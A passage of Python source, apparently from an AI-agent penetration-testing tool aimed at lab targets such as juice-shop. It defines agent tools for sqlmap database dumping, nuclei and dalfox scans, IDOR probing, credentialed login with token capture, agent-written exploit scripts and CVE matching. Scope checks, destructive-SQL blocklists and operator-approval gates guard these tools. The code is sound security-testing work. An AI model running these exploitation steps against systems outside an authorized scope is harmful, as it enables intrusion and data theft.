            _write_blocked("sqli_exploit", target, "extra_flags matched a destructive-command pattern")
            return "Refused: extra_flags match a destructive-command pattern."
        if any(contains_destructive_sql(f) for f in extra):
            _write_blocked("sqli_exploit", target, "extra_flags contain a destructive SQL keyword")
            return "Refused: extra_flags contain a destructive SQL keyword."
        if post_data and contains_destructive_sql(post_data):
            _write_blocked("sqli_exploit", target, "post_data contains a destructive SQL keyword")
            return "Refused: post_data contains a destructive SQL keyword."
        approved, modified = await _request_approval(
            "SQL Injection", "sqlmap --dump-all", url,
            proposed={"extra_flags": extra, "post_data": post_data} if post_data else {"extra_flags": extra},
        )
        if not approved:
            return "Exploitation denied or timed out by operator — not attempted."
        # FR06-08: the operator may have edited extra_flags before approving
        # — re-check FR04-08 against whatever's actually about to run, not
        # just the agent's original (pre-modify) proposal.
        extra = modified.get("extra_flags", extra)
        if any(contains_destructive_sql(f) for f in extra):
            _write_blocked("sqli_exploit", target, "operator-modified extra_flags contain a destructive SQL keyword")
            return "Refused: the modified extra_flags contain a destructive SQL keyword."
        command = [
            "sqlmap", "-u", url, "--batch", "--dump-all", "--exclude-sysdbs",
            "--output-dir=/root/output/sqlmap", "--random-agent",
            *(["--data", post_data] if post_data else []), *extra,
        ]
        result = await _run(command, timeout_override=settings.TOOL_TIMEOUT_SQLMAP_EXPLOIT)
        raw = result.get("docker_result", "") or ""
        _write_history("sqli_exploit", target, command, raw)
        exploited = exec_helper._check_dump_success(raw)
        try:
            async with exec_helper.driver.session() as session:
                if exploited:
                    # Same ExploitScript/EXPLOITED_VIA schema exploit_finding
                    # uses for every other category — here the "script" is
                    # the exact reproducible sqlmap command line rather than
                    # a Python script, since sqlmap IS the exploit tool for
                    # SQLi (no separate script to write or replay).
                    command_str = " ".join(command)
                    await session.run(
                        """
                        MATCH (h:Host {ip: $target, scanned_by: $username})-[:HAS_VULNERABILITY]->(v:SQLiVulnerability)
                        SET v.exploited = true, v.exploit_script = $cmd
                        MERGE (s:ExploitScript {code: $cmd})
                        SET s.created_at = coalesce(s.created_at, datetime())
                        MERGE (v)-[:EXPLOITED_VIA]->(s)
                        """,
                        target=target, cmd=command_str, username=username,
                    )
                else:
                    await session.run(
                        "MATCH (h:Host {ip: $target, scanned_by: $username})-[:HAS_VULNERABILITY]->(v:SQLiVulnerability) "
                        "SET v.exploited = false",
                        target=target, username=username,
                    )
        except Exception as e:
            print(f"[Neo4j] exploited-flag update failed: {e}")
        if exploited:
            return f"Exploitation succeeded — data was dumped. Output tail:\n{raw[-1200:]}"
        if result.get("error"):
            return f"Exploitation did not complete: {result['error']}"
        return f"sqlmap ran but no data was confirmed dumped. Output tail:\n{raw[-800:]}"

    @tool
    async def nuclei_scan(target_url: str, severity: Optional[str] = None, tags: Optional[str] = None) -> str:
        """Run nuclei against `target_url` — a huge community template
        library covering misconfigurations, exposed panels/files,
        default credentials, known CVEs, header issues, info disclosure,
        and more in one broad pass. `severity` narrows to
        e.g. 'critical,high' if a full run is too noisy; `tags` narrows
        to specific template categories (e.g. 'exposure,misconfig') if
        you already know what you're looking for. Stores any match as a
        finding in the knowledge graph. Good first broad sweep before
        digging into anything specific by hand."""
        scope_refusal = _scope_check("nuclei_scan", target_url)
        if scope_refusal:
            return scope_refusal
        module_refusal = _module_check("web_vuln_scanning", "nuclei_scan", target_url)
        if module_refusal:
            return module_refusal
        safe = re.sub(r"[^a-zA-Z0-9_.-]", "_", _target_from_url(target_url))
        out_file = f"/root/output/nuclei_{safe}.jsonl"
        cmd = ["nuclei", "-u", target_url, "-jsonl", "-o", out_file, "-silent"]
        if severity:
            cmd += ["-severity", severity]
        if tags:
            cmd += ["-tags", tags]
        result = await _run(cmd)
        raw = result.get("docker_result", "") or ""
        cat_result = await _run(["cat", out_file])
        raw = (cat_result.get("docker_result") or "") or raw
        target = _target_from_url(target_url)
        _write_history("nuclei", target, cmd, raw)
        findings = exec_helper.parse_nuclei_output(raw)
        if not findings:
            return "nuclei found nothing (or the command failed)."
        for f in findings:
            f["category"] = "Security Misconfiguration"
        await exec_helper._store_generic_finding(target, findings)
        sample = "; ".join(f"{f['vuln_type']} ({f['severity']})" for f in findings[:10])
        return f"nuclei found {len(findings)} match(es). Sample: {sample}"

    @tool
    async def dalfox_scan(target_url: str) -> str:
        """Run dalfox against `target_url` (include a query parameter to
        test, e.g. 'http://juice-shop:3000/rest/products/search?q=test')
        to check for reflected/DOM XSS. Stores any confirmed finding in
        the knowledge graph."""
        scope_refusal = _scope_check("dalfox_scan", target_url)
        if scope_refusal:
            return scope_refusal
        module_refusal = _module_check("web_vuln_scanning", "dalfox_scan", target_url)
        if module_refusal:
            return module_refusal
        safe = re.sub(r"[^a-zA-Z0-9_.-]", "_", _target_from_url(target_url))
        out_file = f"/root/output/dalfox_{safe}.json"
        cmd = ["dalfox", "url", target_url, "--format", "json", "-o", out_file, "--silence"]
        result = await _run(cmd)
        cat_result = await _run(["cat", out_file])
        raw = cat_result.get("docker_result") or result.get("docker_result") or ""
        target = _target_from_url(target_url)
        _write_history("dalfox", target, cmd, raw)
        findings = exec_helper.parse_dalfox_output(raw)
        if not findings:
            return "dalfox found nothing (or the command failed)."
        for f in findings:
            f["category"] = "XSS"
        await exec_helper._store_generic_finding(target, findings)
        sample = "; ".join(f"param={f.get('parameter')}" for f in findings[:10])
        return f"dalfox confirmed {len(findings)} XSS finding(s). Sample: {sample}"

    @tool
    async def access_control_scan(
        target: str, url_template: str, id_values: Optional[List[int]] = None,
        auth_header: Optional[str] = None,
    ) -> str:
        """Dedicated Broken Access Control / IDOR tester (OWASP A01).
        `url_template` MUST contain the literal '{id}' where an object
        identifier goes, e.g. 'http://juice-shop:3000/api/Users/{id}' or
        'http://juice-shop:3000/rest/basket/{id}'. It requests several IDs
        (`id_values`, default 1..6) — optionally authenticated via
        `auth_header`, ONE header line such as 'Authorization: Bearer <jwt>'
        or 'Cookie: token=<...>' — and looks for the IDOR signature:
        two-or-more IDs returning HTTP 200 with DISTINCT bodies, i.e. you
        can read objects that don't belong to the caller. With no
        `auth_header` a 200 means the endpoint is reachable with NO
        authentication at all (forced browsing / missing authz).

        This only DETECTS (a light, read-only GET probe over a handful of
        IDs — the same detect-vs-exploit line sqli_scan draws against
        sqli_exploit); it does NOT dump a whole table. To PROVE impact
        (actually read another specific user's private data) call
        exploit_finding next with category 'Broken Access Control' — that
        one pauses for live operator approval. Stores any confirmed
        finding under category 'Broken Access Control'."""
        scope_refusal = _scope_check("access_control_scan", url_template)
        if scope_refusal:
            return scope_refusal
        module_refusal = _module_check("web_vuln_scanning", "access_control_scan", url_template)
        if module_refusal:
            return module_refusal
        if "{id}" not in url_template:
            return ("Refused: url_template must contain the literal '{id}' placeholder, "
                    "e.g. http://host/api/Users/{id}.")
        ids = (id_values or [1, 2, 3, 4, 5, 6])[:25]  # bound: detection, not full enumeration
        header_line = auth_header or ""
        # Runs INSIDE Kali (lab hostnames only resolve there), stdlib
        # urllib only (no `requests` dependency), GET-only / non-mutating.
        script = (
            "import json, urllib.request, urllib.error\n"
            f"TPL = {url_template!r}\n"
            f"IDS = {ids!r}\n"
            f"HDR = {header_line!r}\n"
            "out = []\n"
            "for i in IDS:\n"
            "    u = TPL.replace('{id}', str(i))\n"
            "    req = urllib.request.Request(u)\n"
            "    if HDR and ':' in HDR:\n"
            "        k, v = HDR.split(':', 1); req.add_header(k.strip(), v.strip())\n"
            "    try:\n"
            "        r = urllib.request.urlopen(req, timeout=10)\n"
            "        body = r.read(); status = r.getcode()\n"
            "    except urllib.error.HTTPError as e:\n"
            "        body = e.read(); status = e.code\n"
            "    except Exception as ex:\n"
            "        out.append({'id': i, 'status': -1, 'len': 0, 'err': str(ex)[:80]}); continue\n"
            "    out.append({'id': i, 'status': status, 'len': len(body),\n"
            "                'snippet': body[:80].decode('utf-8', 'replace')})\n"
            "print(json.dumps(out))\n"
        )
        raw = await _exec_python_in_kali(script)
        _write_history("access_control", target, ["python3", "<idor_probe>"], raw)
        try:
            results = json.loads(raw.strip().splitlines()[-1])
        except Exception:
            return f"access_control_scan probe produced no parseable output: {raw[-300:]}"
        ok200 = [r for r in results if r.get("status") == 200 and r.get("len", 0) > 0]
        distinct = {(r["status"], r["len"], r.get("snippet")) for r in ok200}
        summary = "; ".join(
            f"id={r['id']}->{r.get('status')}({r.get('len', 0)}b)" for r in results
        )
        # IDOR signal: >=2 IDs each returning 200 with DISTINCT bodies means
        # distinct objects were actually read (not one shared error page).
        if not (len(ok200) >= 2 and len(distinct) >= 2):
            return (f"No clear IDOR/broken-access signal on {url_template} "
                    f"(need >=2 IDs returning 200 with distinct bodies). Observed: {summary}")
        authed = bool(header_line)
        vuln_type = ("IDOR (reads other users' objects by id)" if authed
                     else "Missing authorization (unauthenticated object access)")
        evidence = (f"{len(ok200)} of {len(results)} IDs returned HTTP 200 with distinct bodies via "
                    f"{url_template} ({'authenticated' if authed else 'NO auth header'}). Per-id: {summary}")
        await exec_helper._store_generic_finding(target, [{
            "category": "Broken Access Control", "vuln_type": vuln_type,
            "target_endpoint": url_template, "parameter": "id",
            "evidence": evidence[:1000], "severity": "high",
            "exploited": False, "source_tool": "access_control_scan",
        }])
        return (f"BROKEN ACCESS CONTROL confirmed: {vuln_type}. {evidence} Stored. "
                f"Call exploit_finding(category='Broken Access Control', vuln_type={vuln_type!r}, "
                f"target_endpoint={url_template!r}, parameter='id', code=...) to prove impact "
                f"(reads a specific other user's data — pauses for operator approval).")

    @tool
    async def authenticate(
        target: str, login_url: str, username: str, password: str,
        username_field: str = "email", password_field: str = "password",
        content_type: str = "json",
    ) -> str:
        """Authenticated-testing enabler (credentialed testing — normally
        out of pure black-box scope; this brings it in). Logs in to
        `login_url` with operator-supplied credentials and returns a
        ready-to-use auth header line you can hand to other tools
        (access_control_scan's `auth_header`, or a run_python_script
        probe) so the rest of the assessment runs AS that user instead of
        anonymously — which is what makes real IDOR / privilege-escalation
        testing possible.

        `username_field`/`password_field` are the body field names the app
        expects (default email/password — e.g. juice-shop's
        /rest/user/login). `content_type` is 'json' (default) or 'form'
        (x-www-form-urlencoded). It captures BOTH a bearer token (searched
        for in the JSON response under common keys: token, access_token,
        accessToken, jwt, id_token) AND any Set-Cookie session, and tells
        you which to use. This uses credentials the operator supplies for a
        sanctioned test — it does NOT brute-force (for that, run_security_tool
        with hydra, which is approval-gated)."""
        scope_refusal = _scope_check("authenticate", login_url)
        if scope_refusal:
            return scope_refusal
        as_form = content_type.lower() == "form"
        script = (
            "import json, urllib.request, urllib.error, urllib.parse\n"
            f"URL = {login_url!r}\n"
            f"U = {username!r}; P = {password!r}\n"
            f"UF = {username_field!r}; PF = {password_field!r}\n"
            f"AS_FORM = {as_form!r}\n"
            "payload = {UF: U, PF: P}\n"
            "if AS_FORM:\n"
            "    data = urllib.parse.urlencode(payload).encode(); ct = 'application/x-www-form-urlencoded'\n"
            "else:\n"
            "    data = json.dumps(payload).encode(); ct = 'application/json'\n"
            "req = urllib.request.Request(URL, data=data, headers={'Content-Type': ct})\n"
            "status=None; body=b''; cookies=[]\n"
            "try:\n"
            "    r = urllib.request.urlopen(req, timeout=15)\n"
            "    body = r.read(); status = r.getcode(); cookies = r.headers.get_all('Set-Cookie') or []\n"
            "except urllib.error.HTTPError as e:\n"
            "    body = e.read(); status = e.code; cookies = e.headers.get_all('Set-Cookie') or []\n"
            "except Exception as ex:\n"
            "    print(json.dumps({'ok': False, 'err': str(ex)[:120]})); raise SystemExit\n"
            "token=None\n"
            "try:\n"
            "    j = json.loads(body.decode('utf-8','replace'))\n"
            "    KEYS = ('token','access_token','accessToken','jwt','id_token')\n"
            "    def find(o):\n"
            "        if isinstance(o, dict):\n"
            "            for k,v in o.items():\n"
            "                if k in KEYS and isinstance(v,str) and v: return v\n"
            "            for v in o.values():\n"
            "                t=find(v)\n"
            "                if t: return t\n"
            "        elif isinstance(o, list):\n"
            "            for v in o:\n"
            "                t=find(v)\n"
            "                if t: return t\n"
            "        return None\n"
            "    token = find(j)\n"
            "except Exception:\n"
            "    pass\n"
            "cookie_hdr = '; '.join(c.split(';',1)[0] for c in cookies) if cookies else None\n"
            "print(json.dumps({'ok': status in (200,201) and bool(token or cookie_hdr),\n"
            "    'status': status, 'token': token, 'cookie': cookie_hdr,\n"
            "    'body': body[:150].decode('utf-8','replace')}))\n"
        )
        raw = await _exec_python_in_kali(script)
        _write_history("authenticate", target, ["python3", "<login>"], raw)
        try:
            res = json.loads(raw.strip().splitlines()[-1])
        except Exception:
            return f"authenticate probe produced no parseable output: {raw[-300:]}"
        if not res.get("ok"):
            return (f"Authentication did NOT yield a usable session (HTTP {res.get('status')}). "
                    f"Check credentials / field names / content_type. Response head: {res.get('body','')!r}")
        lines = []
        if res.get("token"):
            lines.append(f"Authorization: Bearer {res['token']}")
        if res.get("cookie"):
            lines.append(f"Cookie: {res['cookie']}")
        return (f"Authenticated as '{username}' (HTTP {res.get('status')}). Use this auth header with "
                f"other tools (e.g. access_control_scan's auth_header): {'  |  '.join(lines)}")

    @tool
    async def store_finding(
        target: str, category: str, vuln_type: str, target_endpoint: str,
        parameter: Optional[str] = None, evidence: Optional[str] = None,
        severity: str = "medium", exploited: bool = False, source_tool: Optional[str] = None,
    ) -> str:
        """Record a confirmed (or strongly suspected — say so in
        `evidence`) vulnerability that isn't SQL injection (sqli_scan/
        sqli_exploit store their own, don't duplicate here). `category`
        is a short label of your own choosing, e.g. 'XSS', 'IDOR',
        'SSRF', 'CORS', 'Broken Authentication', 'Business Logic',
        'Security Misconfiguration' — there's no fixed list, use
        whatever best describes what you found. Call this the moment
        you confirm something; don't wait until the end. If you're one
        of several agents running concurrently, this is how your
        findings reach the final report.

        Do NOT call this to record that you tested something and found
        nothing (e.g. vuln_type='none', or evidence like 'no SQL
        injection confirmed' / 'scans conducted, no vulnerabilities
        found') — that is not a finding, it will be refused, and it has
        no business being in a report's findings section next to things
        that are actually wrong. There's no separate tool needed to log
        a clean result either; coverage of what was investigated is
        already tracked from the planner's assignment, not from calls
        to this tool. Only call this when something is genuinely wrong.

        `exploited=True` means you actually demonstrated real impact —
        e.g. you genuinely read another user's private data for an
        IDOR, actually forced/hijacked a session for a fixation bug,
        actually triggered the SSRF against an internal target — NOT
        just that the bug exists. Confirming a bug exists is NOT the
        same as exploiting it; leave `exploited` as the default `False`
        for a plain confirmation. To go from "confirmed" to "exploited"
        with real proof, call `exploit_finding` with the same category/
        vuln_type/target_endpoint/parameter — it handles getting
        operator approval, running your exploit script, and updating
        this flag + saving the script as reproducible proof once it
        actually works. Don't set `exploited=True` here yourself without
        having gone through that."""
        scope_refusal = _scope_check("store_finding", target)
        if scope_refusal:
            return scope_refusal
        if _is_negative_result(vuln_type, evidence):
            return (f"Refused: '{vuln_type}' / '{evidence}' reads as a negative result, not a "
                     "finding — store_finding is only for something that's genuinely wrong. "
                     "Nothing was stored; no action needed if there really is nothing here.")
        finding = {
            "category": category, "vuln_type": vuln_type, "target_endpoint": target_endpoint,
            "parameter": parameter, "evidence": (evidence or "")[:1000],
            "severity": severity, "exploited": exploited, "source_tool": source_tool,
        }
        await exec_helper._store_generic_finding(target, [finding])
        return f"Finding stored: {category} — {vuln_type} on {target_endpoint}"

    @tool
    async def exploit_finding(
        target: str, category: str, vuln_type: str, target_endpoint: str,
        parameter: Optional[str] = None, code: str = "",
    ) -> str:
        """Attempt REAL exploitation of a finding you already confirmed
        (via store_finding) — not just detection. `target`/`category`/
        `vuln_type`/`target_endpoint`/`parameter` must match an existing
        finding exactly (same values you used in store_finding) so this
        can find it. Write `code` the same way you would for
        run_python_script: a script that actually demonstrates impact
        (reads the other user's data for an IDOR, actually forces/
        hijacks a session for a fixation bug, actually reaches an
        internal target for an SSRF, etc.) — not SQL injection, use
        sqli_exploit for that.

        This ALWAYS pauses for live operator approval first, every time
        — you cannot skip or bypass that, and it applies again even on
        a repeat call. If this exact finding was already exploited
        successfully before, your `code` is ignored and the proven
        script is replayed instead — don't bother rewriting it, just
        call this again with the same identifying arguments and the
        system reuses what already worked."""
        scope_refusal = _scope_check("exploit_finding", target)
        if scope_refusal:
            return scope_refusal
        module_refusal = _module_check("exploitation", "exploit_finding", target)
        if module_refusal:
            return module_refusal
        match_params = {
            "target": target, "category": category, "vuln_type": vuln_type,
            "target_endpoint": target_endpoint, "parameter": parameter, "username": username,
        }
        saved_script = None
        try:
            async with exec_helper.driver.session() as session:
                res = await session.run(
                    """
                    MATCH (h:Host {ip: $target, scanned_by: $username})-[:HAS_VULNERABILITY]->(v:Vulnerability)
                    WHERE v.category = $category AND v.vuln_type = $vuln_type
                      AND v.target_endpoint = $target_endpoint
                      AND coalesce(v.parameter, '') = coalesce($parameter, '')
                    RETURN v.exploit_script AS script
                    """,
                    match_params,
                )
                record = await res.single()
                if record:
                    saved_script = record["script"]
        except Exception as e:
            print(f"[Neo4j] exploit_finding lookup failed: {e}")

        replaying = bool(saved_script)
        run_code = saved_script if replaying else code
        if not run_code:
            return ("No code provided and no saved exploit script exists for this finding yet — "
                    "write a script that demonstrates real impact and try again.")

        approved, modified = await _request_approval(
            category, vuln_type, target_endpoint, parameter, proposed={"code": run_code}
        )
        if not approved:
            return "Exploitation denied or timed out by operator — not attempted."
        # FR06-08: an edited script here REPLACES run_code entirely — if it
        # succeeds, this edited version (not the agent's original) is what
        # gets saved as proof below, since it's what actually ran.
        run_code = modified.get("code", run_code)

        raw = await _exec_python_in_kali(run_code, timeout=settings.TOOL_TIMEOUT_PYTHON_SCRIPT)
        _write_history("exploit_finding", target, ["python3", "<exploit_script>"], raw)
        succeeded = "Traceback (most recent call last):" not in raw

        if succeeded and not replaying:
            try:
                async with exec_helper.driver.session() as session:
                    await session.run(
                        """
                        MATCH (h:Host {ip: $target, scanned_by: $username})-[:HAS_VULNERABILITY]->(v:Vulnerability)
                        WHERE v.category = $category AND v.vuln_type = $vuln_type
                          AND v.target_endpoint = $target_endpoint
                          AND coalesce(v.parameter, '') = coalesce($parameter, '')
                        SET v.exploited = true, v.exploit_script = $code
                        MERGE (s:ExploitScript {code: $code})
                        SET s.created_at = coalesce(s.created_at, datetime())
                        MERGE (v)-[:EXPLOITED_VIA]->(s)
                        WITH h
                        OPTIONAL MATCH (h)-[:HAS_PATH]->(p:DiscoveredPath {path: $target_endpoint})
                        OPTIONAL MATCH (h)-[:HAS_VULNERABILITY]->(v2:Vulnerability)
                        WHERE v2.category = $category AND v2.vuln_type = $vuln_type
                          AND v2.target_endpoint = $target_endpoint
                        FOREACH (_ IN CASE WHEN p IS NOT NULL AND v2 IS NOT NULL THEN [1] ELSE [] END |
                            MERGE (p)-[:LED_TO]->(v2)
                        )
                        """,
                        {**match_params, "code": run_code},
                    )
            except Exception as e:
                print(f"[Neo4j] exploit_finding save failed: {e}")
            return f"Exploitation succeeded — real impact demonstrated. Script saved as proof. Output:\n{raw[-1500:]}"
        if succeeded and replaying:
            return f"Replayed the proven exploit script — succeeded again. Output:\n{raw[-1500:]}"
        return f"Script ran but raised an error — exploitation not confirmed. Output:\n{raw[-1500:]}"

    @tool
    async def query_knowledge_graph(target: str) -> str:
        """Return everything currently known about `target` from the
        knowledge graph: open ports/services, discovered paths, and any
        confirmed vulnerabilities. Check this before repeating work or
        guessing — especially useful if you're continuing after a pause."""
        hosts = await report_agent._fetch_hosts(target)
        paths = await report_agent._fetch_paths(target)
        vulns = await report_agent._fetch_vulnerabilities(target)
        return json.dumps({
            "hosts": hosts,
            "discovered_path_count": len(paths),
            "discovered_paths_sample": paths[:30],
            "vulnerabilities": vulns,
        }, indent=2, default=str)

    async def _write_cve_match(target: str, number: str, name: str, cvss, confidence: float,
                                reasoning: str, host_version_field: str, host_version_value: str) -> None:
        """Shared by fingerprint_and_match_cve's PHP and generic-product
        paths: records the match on the WORKING graph as a lightweight
        :CVERef pointer (see the module comment above _kg_driver for why
        it's a pointer and not a real edge into the knowledge-graph
        instance)."""
        async with exec_helper.driver.session() as session:
            await session.run(
                f"""
                MERGE (h:Host {{ip: $target, scanned_by: $username}})
                SET h.{host_version_field} = $host_version_value
                MERGE (ref:CVERef {{number: $number}})
                SET ref.name = $name, ref.cvss = $cvss
                MERGE (h)-[r:POTENTIALLY_VULNERABLE_TO]->(ref)
                SET r.confidence = $confidence, r.reasoning = $reasoning, r.matched_at = datetime()
                """,
                {"target": target, "host_version_value": host_version_value, "number": number,
                 "name": name, "cvss": cvss, "confidence": confidence, "reasoning": reasoning,
                 "username": username},
            )

    @tool
    async def fingerprint_and_match_cve(target: str, base_url: str) -> str:
        """Fingerprint `target` over HTTP — checks Server/X-Powered-By
        (reveals the PHP version banner when expose_php is on, which it is
        by default) AND any OTHER response header that names a product and
        its version the same way (e.g. X-Jenkins, X-AspNet-Version,
        X-Generator, X-Drupal-Cache — any "ProductName: 1.2.3"-shaped
        header, not just these two specific names). If a scan tool
        (nuclei, etc.) already flagged such a header as "uncommon" or
        unusual, that is this tool's signal to call now — don't route an
        exact version string to match_technique_by_description just
        because another tool's wording called it an "oddity"; a literal
        product+version string is ALWAYS this tool's job first, semantic
        matching is for behavioral signals with no literal version in
        them at all. Then reason over the separate CVE knowledge graph (a
        security-team-curated graph of CVEs, their affected
        product/version ranges, and the attack-pattern "shape" each one
        needs — NOT query_knowledge_graph, which is about per-target scan
        findings, not CVEs).

        This traverses that graph the way a human analyst would: take the
        fingerprinted product+version, find every CVE whose affected
        range covers it, then check which of that CVE's required
        attack-patterns (e.g. "File-based Session Handler",
        "session.upload_progress Abuse") the target plausibly has based
        on what you already know (its cookies, its stack). The CVE whose
        pattern-shape overlaps most with the target is the strongest
        match — call this reasoning, not a lookup table; there's no API
        that maps a banner straight to a CVE number here.

        Call this once you have a version banner for the target (from
        nmap_scan/spider_site/a raw request). Records a
        (:Host)-[:POTENTIALLY_VULNERABLE_TO]->(:CVE) edge in the graph for
        every match found, with the reasoning attached, so the match is
        visible in the knowledge graph view. Returns the ranked matches
        with the reasoning trail — feed the strongest match's CVE number
        into attempt_cve_exploit next."""
        scope_refusal = _scope_check("fingerprint_and_match_cve", target)
        if scope_refusal:
            return scope_refusal
        url = base_url if base_url.startswith("http") else f"http://{base_url}"
        probe_code = (
            "import urllib.request, json\n"
            f"req = urllib.request.Request({url!r}, headers={{'User-Agent': 'PenScan'}})\n"
            "try:\n"
            "    resp = urllib.request.urlopen(req, timeout=10)\n"
            "except urllib.error.HTTPError as e:\n"
            "    resp = e\n"
            "headers = dict(resp.headers.items())\n"
            "print(json.dumps({'status': resp.status if hasattr(resp,'status') else resp.code, "
            "'headers': headers, 'cookies': headers.get('Set-Cookie', '')}))\n"
        )
        raw = await _exec_python_in_kali(probe_code, timeout=20)
        try:
            probe = json.loads(raw.strip().splitlines()[-1])
        except Exception:
            return f"Refused: could not parse HTTP probe of {url}. Raw output: {raw[:500]}"

        headers = {k.lower(): v for k, v in probe.get("headers", {}).items()}
        server = headers.get("server", "")
        powered_by = headers.get("x-powered-by", "")
        x_jenkins = headers.get("x-jenkins", "")
        cookie = probe.get("cookies", "")
        version_match = re.search(r"PHP/(\d+)\.(\d+)\.(\d+)", powered_by) or \
            re.search(r"PHP/(\d+)\.(\d+)\.(\d+)", server)
        file_session_signal = "PHPSESSID" in cookie or bool(version_match)

        if version_match:
            major_minor = f"{version_match.group(1)}.{version_match.group(2)}"
            full_version = f"{version_match.group(1)}.{version_match.group(2)}.{version_match.group(3)}"

            async with _kg_driver().session() as session:
                result = await session.run(
                    """
                    MATCH (c:CVE) WHERE c.product IN ['PHP', 'PHP-FPM', 'PHP-CGI'] AND $mm IN c.majors
                    OPTIONAL MATCH (c)-[:USES]->(p:AttackPattern)
                    RETURN c.number AS number, c.name AS name, c.cvss AS cvss, c.summary AS summary,
                           c.fixed AS fixed, c.requires AS requires, c.exploit_status AS exploit_status,
                           collect(p.name) AS patterns
                    ORDER BY c.cvss DESC
                    """,
                    {"mm": major_minor},
                )
                candidates = await result.data()

            if not candidates:
                return (f"Fingerprinted {url} as PHP {full_version} (X-Powered-By: {powered_by}). "
                        f"No CVE in the knowledge graph lists {major_minor} in its affected range — "
                        "no match.")

            ranked = []
            for c in candidates:
                requires = c.get("requires") or []
                # Independent signal we actually have for each required
                # pattern: a PHPSESSID cookie (or any PHP version banner at
                # all) corroborates "this target uses file-based sessions".
                satisfied = [r for r in requires if "session" in r.lower()] if file_session_signal else []
                # confidence: version-range hit (base) + fraction of required
                # patterns we have an independent signal for
                confidence = 0.6 + 0.4 * (len(satisfied) / max(len(requires), 1))
                ranked.append({**c, "confidence": round(confidence, 2),
                                "patterns_satisfied": satisfied})
            ranked.sort(key=lambda c: c["confidence"], reverse=True)
            best = ranked[0]

            reasoning = (
                f"Fingerprint: PHP {full_version} via X-Powered-By header (expose_php on). "
                f"Graph traversal: {len(candidates)} CVE node(s) have '{major_minor}' in their "
                f"affected-majors list for product PHP. Shape match against '{best['number']}' "
                f"({best['name']}): requires {best.get('requires')} — satisfied signal(s): "
                f"{best['patterns_satisfied'] or 'version range only'} "
                f"(PHPSESSID cookie observed: {file_session_signal}). "
                f"Unpatched if < {best.get('fixed')}."
            )
            await _write_cve_match(target, best["number"], best["name"], best["cvss"],
                                    best["confidence"], reasoning, host_version_field="php_version",
                                    host_version_value=full_version)
            _write_history("fingerprint_and_match_cve", target, ["match_cve", url], reasoning)
            summary_lines = [reasoning, "", "Ranked candidates:"]
            for c in ranked:
                summary_lines.append(
                    f"  - {c['number']} ({c['name']}), CVSS {c['cvss']}, confidence {c['confidence']}, "
                    f"status={c['exploit_status']}"
                )
            return "\n".join(summary_lines)

        # Not PHP — try the small set of other products whose Server/
        # X-Powered-By banner actually names both product and version in
        # one string (Apache httpd does; most others, like Tomcat's bare
        # "Apache-Coyote/1.1" banner, don't reveal their own version this
        # way and are deliberately NOT guessed at here).
        for banner_regex, product_hint in _GENERIC_BANNER_PRODUCTS:
            m = banner_regex.search(server) or banner_regex.search(powered_by) or banner_regex.search(x_jenkins)
            if not m:
                continue
            full_version = m.group(1)

            # product_fulltext (CREATE FULLTEXT INDEX ... FOR (n:Software|CVE)
            # ON EACH [n.name, n.product]) replaces a WHERE toLower(...)
            # CONTAINS toLower($hint) scan — a function-wrapped property
            # can't use a normal b-tree index, so that pattern was a full
            # scan over every CVE-AFFECTS-Software edge; this is index-backed.
            async with _kg_driver().session() as session:
                result = await session.run(
                    """
                    CALL db.index.fulltext.queryNodes('product_fulltext', $hint) YIELD node
                    CALL (node) {
                        WITH node
                        MATCH (node)<-[:AFFECTS]-(c:CVE)
                        RETURN c
                        UNION
                        WITH node
                        MATCH (node:CVE)
                        RETURN node AS c
                    }
                    WITH DISTINCT c
                    // product_fulltext's tokenizer OR-matches each word in $hint
                    // separately, so a hint like "Apache Solr" also returns every
                    // OTHER "Apache <anything>" CVE (Tomcat, Struts, OFBiz...) —
                    // this CONTAINS filter on the already-small post-fulltext set
                    // (not a full-label scan, so no index gap re-opened here) cuts
                    // those back down to CVEs actually about this product before
                    // version-range comparison ever runs, which is what matters:
                    // a Solr version number can otherwise numerically fall inside
                    // an unrelated Tomcat/OFBiz range purely by coincidence.
                    WHERE toLower(c.product) CONTAINS toLower($hint) OR toLower(c.name) CONTAINS toLower($hint)
                    OPTIONAL MATCH (c)-[:USES]->(w:WeaknessCategory)
                    RETURN c.number AS number, c.name AS name, c.cvss AS cvss,
                           c.summary AS summary, c.version_ranges AS version_ranges,
                           c.exploit_status AS exploit_status, collect(w.name) AS weaknesses
                    ORDER BY c.cvss DESC
                    """,
                    {"hint": product_hint},
                )
                all_candidates = await result.data()

            in_range, unknown_range = [], []
            for c in all_candidates:
                verdict = _version_in_any_range(full_version, c.get("version_ranges") or [])
                if verdict is True:
                    in_range.append(c)
                elif verdict is None:
                    unknown_range.append(c)

            if not all_candidates:
                return (f"Fingerprinted {url} as {product_hint} {full_version} (Server: '{server}'). "
                        f"No CVE in the knowledge graph affects a product matching '{product_hint}' — no match.")
            if not in_range and not unknown_range:
                return (f"Fingerprinted {url} as {product_hint} {full_version} (Server: '{server}'). "
                        f"{len(all_candidates)} CVE(s) affect '{product_hint}' in the knowledge graph, "
                        f"but none list a version range covering {full_version} — likely patched.")

            # Confidence is lower than the PHP path's: a version-range match
            # here is purely string-parsed free text, with no independent
            # precondition signal (no equivalent of PHP's PHPSESSID check).
            ranked = [{**c, "confidence": 0.7} for c in in_range] + \
                     [{**c, "confidence": 0.4} for c in unknown_range]
            ranked.sort(key=lambda c: c["confidence"], reverse=True)
            best = ranked[0]
            reasoning = (
                f"Fingerprint: {product_hint} {full_version} via Server header. "
                f"Graph traversal: {len(all_candidates)} CVE(s) affect Software matching "
                f"'{product_hint}'; {len(in_range)} have a parsed version range confirmed to cover "
                f"{full_version}, {len(unknown_range)} have an unparseable/unlisted range (lower "
                f"confidence). Strongest match: {best['number']} ({best['name']}), "
                f"weaknesses: {best.get('weaknesses') or 'unspecified'}."
            )
            await _write_cve_match(target, best["number"], best["name"], best["cvss"],
                                    best["confidence"], reasoning,
                                    host_version_field=f"{product_hint.lower()}_version",
                                    host_version_value=full_version)
            _write_history("fingerprint_and_match_cve", target, ["match_cve", url], reasoning)
            summary_lines = [reasoning, "", "Ranked candidates:"]
            for c in ranked:
                summary_lines.append(
                    f"  - {c['number']} ({c['name']}), CVSS {c['cvss']}, confidence {c['confidence']}, "
                    f"status={c['exploit_status']}"
                )
            return "\n".join(summary_lines)

        return (f"Fingerprint of {url}: Server='{server}', X-Powered-By='{powered_by}'. "
                "No recognized version banner (PHP, Apache httpd) exposed — "
                "cannot match against the CVE graph from this signal alone. "
                "Try another probe (error pages, cookie names) before giving up.")

    @tool
    async def attempt_cve_exploit(target: str, base_url: str, cve_number: str) -> str:
        """Attempt real exploitation of the CVE `cve_number` against
